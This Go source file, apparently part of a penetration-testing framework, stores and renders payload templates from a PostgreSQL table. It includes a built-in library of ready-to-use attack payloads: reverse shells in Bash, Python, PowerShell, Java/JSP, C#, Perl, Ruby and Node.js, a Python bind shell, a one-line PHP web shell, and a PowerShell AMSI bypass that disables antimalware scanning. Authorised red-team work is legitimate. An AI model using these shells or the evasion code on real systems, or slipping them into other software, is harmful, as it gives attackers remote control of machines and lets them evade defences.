package payloads

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"math/rand"
	"strings"
	"text/template"

	"github.com/lib/pq"
	"github.com/vxcontrol/pentagi/backend/pkg/models"
)

// DBTemplateProvider implements TemplateProvider using PostgreSQL
type DBTemplateProvider struct {
	db *sql.DB
}

// NewDBTemplateProvider creates a new database-backed template provider
func NewDBTemplateProvider(db *sql.DB) *DBTemplateProvider {
	return &DBTemplateProvider{db: db}
}

// GetTemplate retrieves a template by name
func (p *DBTemplateProvider) GetTemplate(name string) (*models.PayloadTemplate, error) {
	query := `
		SELECT id, name, description, payload_type, language, template_code,
			variables, supported_os, supported_arch, supports_evasion,
			evasion_techniques, author, version, tags, is_builtin, is_active,
			created_at, updated_at, created_by
		FROM payload_templates WHERE name = $1
	`

	template := &models.PayloadTemplate{}
	var variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON []byte

	err := p.db.QueryRow(query, name).Scan(
		&template.ID, &template.Name, &template.Description, &template.PayloadType,
		&template.Language, &template.TemplateCode, &variablesJSON, &supportedOSJSON,
		&supportedArchJSON, &template.SupportsEvasion, &evasionTechJSON, &template.Author,
		&template.Version, &tagsJSON, &template.IsBuiltin, &template.IsActive,
		&template.CreatedAt, &template.UpdatedAt, &template.CreatedBy,
	)
	if err != nil {
		if err == sql.ErrNoRows {
			return nil, fmt.Errorf("template not found: %s", name)
		}
		return nil, fmt.Errorf("failed to get template: %w", err)
	}

	// Unmarshal JSON arrays
	if err := json.Unmarshal(variablesJSON, &template.Variables); err != nil {
		template.Variables = []string{}
	}
	if err := json.Unmarshal(supportedOSJSON, &template.SupportedOS); err != nil {
		template.SupportedOS = []models.TargetOS{}
	}
	if err := json.Unmarshal(supportedArchJSON, &template.SupportedArch); err != nil {
		template.SupportedArch = []models.TargetArch{}
	}
	if err := json.Unmarshal(evasionTechJSON, &template.EvasionTechniques); err != nil {
		template.EvasionTechniques = []string{}
	}
	if err := json.Unmarshal(tagsJSON, &template.Tags); err != nil {
		template.Tags = []string{}
	}

	return template, nil
}

// GetTemplateByType finds the best matching template by type, language, and OS
func (p *DBTemplateProvider) GetTemplateByType(payloadType models.PayloadType, language models.Language, targetOS models.TargetOS) (*models.PayloadTemplate, error) {
	// Try exact match first
	query := `
		SELECT id, name, description, payload_type, language, template_code,
			variables, supported_os, supported_arch, supports_evasion,
			evasion_techniques, author, version, tags, is_builtin, is_active,
			created_at, updated_at, created_by
		FROM payload_templates
		WHERE payload_type = $1 AND language = $2 AND $3 = ANY(supported_os)
			AND is_active = true
		ORDER BY is_builtin DESC, created_at DESC
		LIMIT 1
	`

	template := &models.PayloadTemplate{}
	var variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON []byte

	err := p.db.QueryRow(query, payloadType, language, targetOS).Scan(
		&template.ID, &template.Name, &template.Description, &template.PayloadType,
		&template.Language, &template.TemplateCode, &variablesJSON, &supportedOSJSON,
		&supportedArchJSON, &template.SupportsEvasion, &evasionTechJSON, &template.Author,
		&template.Version, &tagsJSON, &template.IsBuiltin, &template.IsActive,
		&template.CreatedAt, &template.UpdatedAt, &template.CreatedBy,
	)

	if err != nil {
		if err == sql.ErrNoRows {
			// Try without OS filter
			return p.getTemplateByTypeAndLanguage(payloadType, language)
		}
		return nil, fmt.Errorf("failed to get template: %w", err)
	}

	// Unmarshal JSON arrays
	p.unmarshalTemplateArrays(template, variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON)

	return template, nil
}

// getTemplateByTypeAndLanguage finds template by type and language only
func (p *DBTemplateProvider) getTemplateByTypeAndLanguage(payloadType models.PayloadType, language models.Language) (*models.PayloadTemplate, error) {
	query := `
		SELECT id, name, description, payload_type, language, template_code,
			variables, supported_os, supported_arch, supports_evasion,
			evasion_techniques, author, version, tags, is_builtin, is_active,
			created_at, updated_at, created_by
		FROM payload_templates
		WHERE payload_type = $1 AND language = $2 AND is_active = true
		ORDER BY is_builtin DESC, created_at DESC
		LIMIT 1
	`

	template := &models.PayloadTemplate{}
	var variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON []byte

	err := p.db.QueryRow(query, payloadType, language).Scan(
		&template.ID, &template.Name, &template.Description, &template.PayloadType,
		&template.Language, &template.TemplateCode, &variablesJSON, &supportedOSJSON,
		&supportedArchJSON, &template.SupportsEvasion, &evasionTechJSON, &template.Author,
		&template.Version, &tagsJSON, &template.IsBuiltin, &template.IsActive,
		&template.CreatedAt, &template.UpdatedAt, &template.CreatedBy,
	)

	if err != nil {
		if err == sql.ErrNoRows {
			// Try with just payload type
			return p.getTemplateByTypeOnly(payloadType)
		}
		return nil, fmt.Errorf("failed to get template: %w", err)
	}

	p.unmarshalTemplateArrays(template, variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON)

	return template, nil
}

// getTemplateByTypeOnly finds any template of the given type
func (p *DBTemplateProvider) getTemplateByTypeOnly(payloadType models.PayloadType) (*models.PayloadTemplate, error) {
	query := `
		SELECT id, name, description, payload_type, language, template_code,
			variables, supported_os, supported_arch, supports_evasion,
			evasion_techniques, author, version, tags, is_builtin, is_active,
			created_at, updated_at, created_by
		FROM payload_templates
		WHERE payload_type = $1 AND is_active = true
		ORDER BY is_builtin DESC, created_at DESC
		LIMIT 1
	`

	template := &models.PayloadTemplate{}
	var variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON []byte

	err := p.db.QueryRow(query, payloadType).Scan(
		&template.ID, &template.Name, &template.Description, &template.PayloadType,
		&template.Language, &template.TemplateCode, &variablesJSON, &supportedOSJSON,
		&supportedArchJSON, &template.SupportsEvasion, &evasionTechJSON, &template.Author,
		&template.Version, &tagsJSON, &template.IsBuiltin, &template.IsActive,
		&template.CreatedAt, &template.UpdatedAt, &template.CreatedBy,
	)

	if err != nil {
		return nil, fmt.Errorf("no template found for type %s: %w", payloadType, err)
	}

	p.unmarshalTemplateArrays(template, variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON)

	return template, nil
}

// ListTemplates retrieves templates matching the given filters
func (p *DBTemplateProvider) ListTemplates(filters TemplateFilters) ([]*models.PayloadTemplate, error) {
	query := `
		SELECT id, name, description, payload_type, language, template_code,
			variables, supported_os, supported_arch, supports_evasion,
			evasion_techniques, author, version, tags, is_builtin, is_active,
			created_at, updated_at, created_by
		FROM payload_templates WHERE 1=1
	`
	var args []interface{}
	argIdx := 1

	if filters.PayloadType != "" {
		query += fmt.Sprintf(" AND payload_type = $%d", argIdx)
		args = append(args, filters.PayloadType)
		argIdx++
	}

	if filters.Language != "" {
		query += fmt.Sprintf(" AND language = $%d", argIdx)
		args = append(args, filters.Language)
		argIdx++
	}

	if filters.TargetOS != "" {
		query += fmt.Sprintf(" AND $%d = ANY(supported_os)", argIdx)
		args = append(args, filters.TargetOS)
		argIdx++
	}

	if filters.IsActive != nil {
		query += fmt.Sprintf(" AND is_active = $%d", argIdx)
		args = append(args, *filters.IsActive)
		argIdx++
	}

	if len(filters.Tags) > 0 {
		query += fmt.Sprintf(" AND tags && $%d", argIdx)
		args = append(args, pq.Array(filters.Tags))
		argIdx++
	}

	query += " ORDER BY is_builtin DESC, name ASC"

	rows, err := p.db.Query(query, args...)
	if err != nil {
		return nil, fmt.Errorf("failed to list templates: %w", err)
	}
	defer rows.Close()

	var templates []*models.PayloadTemplate
	for rows.Next() {
		template := &models.PayloadTemplate{}
		var variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON []byte

		err := rows.Scan(
			&template.ID, &template.Name, &template.Description, &template.PayloadType,
			&template.Language, &template.TemplateCode, &variablesJSON, &supportedOSJSON,
			&supportedArchJSON, &template.SupportsEvasion, &evasionTechJSON, &template.Author,
			&template.Version, &tagsJSON, &template.IsBuiltin, &template.IsActive,
			&template.CreatedAt, &template.UpdatedAt, &template.CreatedBy,
		)
		if err != nil {
			return nil, fmt.Errorf("failed to scan template: %w", err)
		}

		p.unmarshalTemplateArrays(template, variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON)
		templates = append(templates, template)
	}

	return templates, rows.Err()
}

// unmarshalTemplateArrays unmarshals JSON arrays for a template
func (p *DBTemplateProvider) unmarshalTemplateArrays(
	template *models.PayloadTemplate,
	variablesJSON, supportedOSJSON, supportedArchJSON, evasionTechJSON, tagsJSON []byte,
) {
	if err := json.Unmarshal(variablesJSON, &template.Variables); err != nil {
		template.Variables = []string{}
	}
	if err := json.Unmarshal(supportedOSJSON, &template.SupportedOS); err != nil {
		template.SupportedOS = []models.TargetOS{}
	}
	if err := json.Unmarshal(supportedArchJSON, &template.SupportedArch); err != nil {
		template.SupportedArch = []models.TargetArch{}
	}
	if err := json.Unmarshal(evasionTechJSON, &template.EvasionTechniques); err != nil {
		template.EvasionTechniques = []string{}
	}
	if err := json.Unmarshal(tagsJSON, &template.Tags); err != nil {
		template.Tags = []string{}
	}
}

// CreateTemplate creates a new template
func (p *DBTemplateProvider) CreateTemplate(ctx context.Context, template *models.PayloadTemplate) error {
	query := `
		INSERT INTO payload_templates (
			id, name, description, payload_type, language, template_code,
			variables, supported_os, supported_arch, supports_evasion,
			evasion_techniques, author, version, tags, is_builtin, is_active,
			created_at, updated_at, created_by
		) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, $13, $14, $15, $16, $17, $18, $19)
	`

	variablesJSON, _ := json.Marshal(template.Variables)
	supportedOSJSON, _ := json.Marshal(template.SupportedOS)
	supportedArchJSON, _ := json.Marshal(template.SupportedArch)
	evasionTechJSON, _ := json.Marshal(template.EvasionTechniques)
	tagsJSON, _ := json.Marshal(template.Tags)

	_, err := p.db.ExecContext(ctx, query,
		template.ID, template.Name, template.Description, template.PayloadType,
		template.Language, template.TemplateCode, variablesJSON, supportedOSJSON,
		supportedArchJSON, template.SupportsEvasion, evasionTechJSON, template.Author,
		template.Version, tagsJSON, template.IsBuiltin, template.IsActive,
		template.CreatedAt, template.UpdatedAt, template.CreatedBy,
	)

	return err
}

// UpdateTemplate updates an existing template
func (p *DBTemplateProvider) UpdateTemplate(ctx context.Context, template *models.PayloadTemplate) error {
	query := `
		UPDATE payload_templates SET
			name = $1, description = $2, template_code = $3, variables = $4,
			supported_os = $5, supported_arch = $6, supports_evasion = $7,
			evasion_techniques = $8, version = $9, tags = $10, is_active = $11,
			updated_at = $12
		WHERE id = $13
	`

	variablesJSON, _ := json.Marshal(template.Variables)
	supportedOSJSON, _ := json.Marshal(template.SupportedOS)
	supportedArchJSON, _ := json.Marshal(template.SupportedArch)
	evasionTechJSON, _ := json.Marshal(template.EvasionTechniques)
	tagsJSON, _ := json.Marshal(template.Tags)

	_, err := p.db.ExecContext(ctx, query,
		template.Name, template.Description, template.TemplateCode, variablesJSON,
		supportedOSJSON, supportedArchJSON, template.SupportsEvasion,
		evasionTechJSON, template.Version, tagsJSON, template.IsActive,
		template.UpdatedAt, template.ID,
	)

	return err
}

// DeleteTemplate soft-deletes a template (sets is_active = false)
func (p *DBTemplateProvider) DeleteTemplate(ctx context.Context, id string) error {
	query := `UPDATE payload_templates SET is_active = false, updated_at = NOW() WHERE id = $1`
	_, err := p.db.ExecContext(ctx, query, id)
	return err
}

// TemplateRenderer handles template variable substitution
type TemplateRenderer struct {
	funcs template.FuncMap
}

// NewTemplateRenderer creates a new template renderer
func NewTemplateRenderer() *TemplateRenderer {
	return &TemplateRenderer{
		funcs: template.FuncMap{
			"upper": strings.ToUpper,
			"lower": strings.ToLower,
			"title": strings.Title,
			"replace": strings.ReplaceAll,
			"b64encode": func(s string) string {
				return base64.StdEncoding.EncodeToString([]byte(s))
			},
			"hexencode": func(s string) string {
				return hex.EncodeToString([]byte(s))
			},
			"random": func(length int) string {
				const charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
				b := make([]byte, length)
				rand.Read(b)
				for i := range b {
					b[i] = charset[int(b[i])%len(charset)]
				}
				return string(b)
			},
		},
	}
}

// Render renders a template with the given data
func (r *TemplateRenderer) Render(templateStr string, data interface{}) (string, error) {
	tmpl, err := template.New("payload").Funcs(r.funcs).Parse(templateStr)
	if err != nil {
		return "", fmt.Errorf("failed to parse template: %w", err)
	}

	var buf bytes.Buffer
	if err := tmpl.Execute(&buf, data); err != nil {
		return "", fmt.Errorf("failed to execute template: %w", err)
	}

	return buf.String(), nil
}

// RenderTemplateData contains data for template rendering
type RenderTemplateData struct {
	ListenerHost string
	ListenerPort int
	TargetOS     string
	TargetArch   string
	EDRType      string
	AMSIBypass   bool
	ETWBypass    bool
	Command      string
	Name         string
}

// Built-in template library for common payloads
var BuiltInTemplates = []models.PayloadTemplate{
	{
		Name:         "bash_reverse_tcp",
		Description:  "Bash reverse shell using /dev/tcp",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguageBash,
		TemplateCode: `#!/bin/bash
# Reverse shell - {{.Name}}
LHOST="{{.ListenerHost}}"
LPORT={{.ListenerPort}}
/bin/bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1 &`,
		Variables:   []string{"ListenerHost", "ListenerPort", "Name"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux},
		Tags:        []string{"basic", "linux", "bash", "tcp"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:         "python_reverse_tcp",
		Description:  "Python reverse shell with error handling",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguagePython,
		TemplateCode: `#!/usr/bin/env python3
import socket,subprocess,os,sys
try:
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect(('{{.ListenerHost}}',{{.ListenerPort}}))
    os.dup2(s.fileno(),0)
    os.dup2(s.fileno(),1)
    os.dup2(s.fileno(),2)
    subprocess.call(['/bin/sh','-i'])
except:
    sys.exit(0)`,
		Variables:   []string{"ListenerHost", "ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin, models.TargetOSWindows},
		Tags:        []string{"basic", "python", "cross-platform", "tcp"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:        "powershell_reverse_tcp",
		Description: "PowerShell reverse shell with optional AMSI bypass",
		PayloadType: models.PayloadTypeReverseShell,
		Language:    models.LanguagePowerShell,
		TemplateCode: `$LHOST="{{.ListenerHost}}";$LPORT={{.ListenerPort}}
{{if .AMSIBypass}}
# AMSI Bypass
$a=[Ref].Assembly.GetTypes()|Where-Object{$_.Name-like"*iUtils"}
$b=$a.GetFields('NonPublic,Static')|Where-Object{$_.Name-like"*Context"}
$b.SetValue($null,[IntPtr]::Zero)
{{end}}
$c=New-Object System.Net.Sockets.TCPClient($LHOST,$LPORT)
$s=$c.GetStream()
[byte[]]$b=0..65535|%{0}
while(($i=$s.Read($b,0,$b.Length))-ne 0){
    $d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i)
    $o=(iex $d 2>&1|Out-String)
    $p=$o+'PS '+(pwd).Path+'> '
    $sb=([text.encoding]::ASCII).GetBytes($p)
    $s.Write($sb,0,$sb.Length)
    $s.Flush()
}
$c.Close()`,
		Variables:         []string{"ListenerHost", "ListenerPort", "AMSIBypass"},
		SupportedOS:       []models.TargetOS{models.TargetOSWindows},
		SupportsEvasion:   true,
		EvasionTechniques: []string{"amsi_bypass"},
		Tags:              []string{"windows", "powershell", "tcp", "amsi"},
		IsBuiltin:         true,
		IsActive:          true,
	},
	{
		Name:         "php_web_shell",
		Description:  "Minimal PHP web shell",
		PayloadType:  models.PayloadTypeWebShell,
		Language:     models.LanguagePHP,
		TemplateCode: `<?php if(isset($_REQUEST['cmd'])){echo '<pre>';system($_REQUEST['cmd']);echo '</pre>';}?>`,
		Variables:    []string{},
		SupportedOS:  []models.TargetOS{models.TargetOSLinux, models.TargetOSWindows},
		Tags:         []string{"web", "php", "minimal"},
		IsBuiltin:    true,
		IsActive:     true,
	},
	{
		Name:         "python_bind_shell",
		Description:  "Python bind shell",
		PayloadType:  models.PayloadTypeBindShell,
		Language:     models.LanguagePython,
		TemplateCode: `#!/usr/bin/env python3
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.bind(('0.0.0.0',{{.ListenerPort}}))
s.listen(1)
c,a=s.accept()
os.dup2(c.fileno(),0)
os.dup2(c.fileno(),1)
os.dup2(c.fileno(),2)
subprocess.call(['/bin/sh','-i'])`,
		Variables:   []string{"ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin},
		Tags:        []string{"bind", "python", "linux"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:         "java_reverse_shell",
		Description:  "Java reverse shell for JSP deployment",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguageJava,
		TemplateCode: `<%@page import="java.lang.*,java.util.*,java.io.*,java.net.*"%>
<%
String LHOST="{{.ListenerHost}}";
int LPORT={{.ListenerPort}};
Socket s=new Socket(LHOST,LPORT);
Process p=new ProcessBuilder("/bin/sh").redirectErrorStream(true).start();
InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
    while(pi.available()>0)so.write(pi.read());
    while(pe.available()>0)so.write(pe.read());
    while(si.available()>0)po.write(si.read());
    so.flush();po.flush();
    Thread.sleep(50);
}
p.destroy();s.close();
%>`,
		Variables:   []string{"ListenerHost", "ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux},
		Tags:        []string{"java", "jsp", "web"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:         "csharp_reverse_tcp",
		Description:  "C# reverse shell for Windows",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguageCSharp,
		TemplateCode: `using System;using System.Diagnostics;using System.IO;using System.Net.Sockets;
class P{
static void Main(){
using(TcpClient c=new TcpClient("{{.ListenerHost}}",{{.ListenerPort}})){
using(Stream s=c.GetStream()){
using(StreamReader r=new StreamReader(s)){
using(StreamWriter w=new StreamWriter(s)){w.AutoFlush=true;
while(true){
string l=r.ReadLine();
if(l==null)break;
Process p=new Process();
p.StartInfo.FileName="cmd.exe";
p.StartInfo.Arguments="/c "+l;
p.StartInfo.UseShellExecute=false;
p.StartInfo.RedirectStandardOutput=true;
p.StartInfo.RedirectStandardError=true;
p.Start();
w.WriteLine(p.StandardOutput.ReadToEnd()+p.StandardError.ReadToEnd());
p.WaitForExit();}}}}}}}`,
		Variables:   []string{"ListenerHost", "ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSWindows},
		Tags:        []string{"csharp", "windows", "tcp"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:         "perl_reverse_tcp",
		Description:  "Perl reverse shell",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguagePerl,
		TemplateCode: `#!/usr/bin/perl
use Socket;
$i="{{.ListenerHost}}";
$p={{.ListenerPort}};
socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));
connect(S,sockaddr_in($p,inet_aton($i)));
open(STDIN,">&S");
open(STDOUT,">&S");
open(STDERR,">&S");
exec("/bin/sh -i");`,
		Variables:   []string{"ListenerHost", "ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin},
		Tags:        []string{"perl", "linux", "tcp"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:         "ruby_reverse_tcp",
		Description:  "Ruby reverse shell",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguageRuby,
		TemplateCode: `#!/usr/bin/env ruby
require 'socket'
s=TCPSocket.new("{{.ListenerHost}}",{{.ListenerPort}})
while cmd=s.gets
    IO.popen(cmd,"r"){|io|s.print io.read}
end`,
		Variables:   []string{"ListenerHost", "ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin},
		Tags:        []string{"ruby", "linux", "tcp"},
		IsBuiltin:   true,
		IsActive:    true,
	},
	{
		Name:         "nodejs_reverse_tcp",
		Description:  "Node.js reverse shell",
		PayloadType:  models.PayloadTypeReverseShell,
		Language:     models.LanguageJavaScript,
		TemplateCode: `var net=require('net');
var spawn=require('child_process').spawn;
var client=new net.Socket();
client.connect({{.ListenerPort}},"{{.ListenerHost}}",function(){
    var sh=spawn('/bin/sh',[]);
    client.pipe(sh.stdin);
    sh.stdout.pipe(client);
    sh.stderr.pipe(client);
});
client.on('error',function(){});`,
		Variables:   []string{"ListenerHost", "ListenerPort"},
		SupportedOS: []models.TargetOS{models.TargetOSLinux, models.TargetOSDarwin},
		Tags:        []string{"nodejs", "javascript", "tcp"},
		IsBuiltin:   true,
		IsActive:    true,
	},
}


